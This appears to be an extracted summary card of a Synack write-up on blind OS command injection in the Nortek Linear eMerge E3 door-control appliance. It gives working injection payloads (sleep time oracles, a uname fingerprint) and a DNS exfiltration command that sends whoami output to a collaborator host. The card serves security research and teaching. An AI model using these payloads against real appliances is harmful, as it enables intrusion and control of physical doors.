# Extracted: Synack blind RCE over DNS (eMerge E3 door-control)
Source: 19-synack-blind-rce-dns-door-control.md | https://www.synack.com/exploits-explained/blind-rce-dns-exfil-door-control-system/

- Vuln type / sub-variant: fully-blind OS command injection; proof + exfil methodology.
- Target type: Nortek Linear eMerge E3 access-control appliance, card_scan.php `ReaderNo` (CVE-2019-7256/CVE-2022-31499). Response echoes params, no command output.
- Recon signal: a numeric-looking param dropped into a system command; response never changes.
- Root cause: `ReaderNo` unsanitized into a shell command.
- Exploitation steps: (1) proportional time oracle `\`sleep 5\``->5.2s, `\`sleep 10\``->10.2s (doubling proves it's the command, not network); (2) conditional fingerprint `\`uname|grep Linux && sleep 5\``; (3) DNS exfil `\`ping -c 1 $(whoami).<collab>\`` -> resolves `lighttpd.<collab>` (whoami=lighttpd). HTTP returns fast (0.5s) because the wait moved to DNS resolution.
- Bypasses: DNS 0x20 encoding (randomized casing lIGhtTpD) is normal, not a broken payload.
- Impact: RCE as lighttpd = full appliance compromise (unencrypted cred DB, hard-coded root pw, physical door control). Critical.
- Bounty: n/a (Synack engagement).
- Lesson: blind != unexploitable. Prove execution with a PROPORTIONAL time oracle (N and 2N), not a single delay; fingerprint with a conditional (`uname|grep Linux && sleep`); exfil output via DNS subdomain labels (base64/hex multi-line output to keep labels valid). In-band file-write templates fail on silent endpoints; OOB uses the one protocol the target can't stay quiet on.
